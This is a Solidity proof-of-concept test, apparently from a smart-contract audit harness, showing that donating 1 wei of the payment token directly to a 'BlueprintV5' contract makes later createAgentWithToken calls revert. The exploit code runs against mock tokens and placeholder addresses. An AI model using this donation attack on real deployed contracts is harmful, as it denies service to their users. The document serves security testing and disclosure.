// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L01_r3 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBAD);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        mockToken.mint(ATTACKER, 10);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
    }

    function _data(bytes32 pid) private view returns (bytes memory) {
        return abi.encodeCall(
            blueprint.createAgentWithToken,
            (pid, "base64Proposal", address(0), "serverURL", address(mockToken))
        );
    }

    function exploit() internal override {
        _setup();
        _impact("token_decimals", 18);

        bytes32 pid1 = keccak256("p1");
        bytes memory d1 = _data(pid1);
        vm.prank(VICTIM);
        bool okBefore = _probe("createAgentWithToken", address(blueprint), d1);
        assertTrue(okBefore, "before should succeed");

        // Attacker donates 1 wei of payment token directly to BlueprintV5
        vm.prank(ATTACKER);
        mockToken.transfer(address(blueprint), 1);

        bytes32 pid2 = keccak256("p2");
        bytes memory d2 = _data(pid2);
        vm.prank(VICTIM);
        bool okAfter = _probe("createAgentWithToken", address(blueprint), d2);
        assertFalse(okAfter, "after should revert (DoS)");
    }
}
